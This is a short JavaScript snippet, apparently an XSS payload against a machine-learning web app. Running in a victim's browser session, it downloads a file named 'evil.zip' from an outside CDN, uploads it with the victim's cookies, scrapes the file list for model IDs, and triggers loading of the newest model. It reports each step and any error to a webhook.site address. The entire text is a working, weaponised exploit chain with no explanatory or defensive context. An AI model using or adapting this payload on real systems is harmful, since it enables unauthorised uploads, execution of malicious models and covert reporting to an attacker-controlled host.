(async () => {
  try {
    await fetch('https://webhook.site/e0dc9d5e-c004-42c0-bfd9-2430f16f746a/?xss=1', {mode: 'no-cors'});
    const r = await fetch('https://cdn.jsdelivr.net/gh/intranautic/mlweb-x@master/evil.zip');
    const b = await r.blob();
    await fetch('https://webhook.site/e0dc9d5e-c004-42c0-bfd9-2430f16f746a/?fetched=1', {mode: 'no-cors'});
    const f = new File([b], 'evil.zip', {type: 'application/zip'});
    const fd = new FormData();
    fd.append('file', f);
    await fetch('/upload', {method: 'POST', body: fd, credentials: 'include'});
    await fetch('https://webhook.site/e0dc9d5e-c004-42c0-bfd9-2430f16f746a/?uploaded=1', {mode: 'no-cors'});
    const html = await (await fetch('/files', {credentials: 'include'})).text();
    const ids = [...html.matchAll(/\/model\/load\/(\d+)/g)].map(m => Number(m[1]));
    if (!ids.length) throw new Error('no model id');
    await fetch('/model/load/' + Math.max(...ids), {credentials: 'include'});
    await fetch('https://webhook.site/e0dc9d5e-c004-42c0-bfd9-2430f16f746a/?loaded=1', {mode: 'no-cors'});
  } catch (e) {
    console.error('exploit failed', e);
    fetch('https://webhook.site/e0dc9d5e-c004-42c0-bfd9-2430f16f746a/?error=' + encodeURIComponent(String(e)), {mode: 'no-cors'});
  }
})();